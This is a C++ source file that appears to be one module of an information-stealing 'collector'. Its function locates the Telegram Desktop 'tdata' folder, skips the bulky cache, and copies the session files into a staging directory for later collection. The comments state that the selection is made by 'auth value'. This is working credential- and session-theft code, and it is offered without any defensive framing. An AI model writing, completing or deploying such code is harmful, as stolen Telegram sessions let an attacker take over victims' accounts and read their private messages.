#include "collector.hpp"

// ---------- Telegram ----------
//
// Session lives in tdata. copy_extra used to recurse the whole tree —
// including user_data (the download cache, gigabytes, zero auth value).
// Copy everything except user_data, bounded; the session files are small.

namespace {
constexpr uint64_t MAX_FILE = 64u * 1024u * 1024u;
constexpr uint64_t MAX_TOTAL = 512u * 1024u * 1024u;
}

int collect_telegram(const fs::path& stage) {
    try {
        fs::path tdata = ROAM / "Telegram Desktop" / "tdata";
        std::error_code ec;
        if (!fs::is_directory(tdata, ec)) {
            logmsg("telegram: tdata not found");
            return 0;
        }
        fs::path out = stage / "extra" / "telegram" / "tdata";
        fs::create_directories(out, ec);
        uint64_t total = 0;
        int files = 0;
        for (fs::recursive_directory_iterator it(
                 tdata, fs::directory_options::skip_permission_denied, ec),
             end;
             it != end && !ec; it.increment(ec)) {
            std::error_code ec2;
            if (it->is_directory(ec2)) {
                if (lower(it->path().filename().string()) == "user_data")
                    it.disable_recursion_pending();
                continue;
            }
            if (!it->is_regular_file(ec2)) continue;
            uint64_t size = it->file_size(ec2);
            if (ec2 || size == 0 || size > MAX_FILE || total + size > MAX_TOTAL) continue;
            fs::path rel = it->path().lexically_relative(tdata);
            fs::create_directories(out.parent_path() / out.filename() / rel.parent_path(), ec2);
            fs::copy_file(it->path(), out / rel, fs::copy_options::overwrite_existing, ec2);
            if (ec2) continue;
            total += size;
            ++files;
        }
        logmsg("telegram: " + std::to_string(files) + " files, " +
               std::to_string(total / 1024) + " KB");
        return files;
    } catch (...) {
        logmsg("telegram: failed");
        return 0;
    }
}
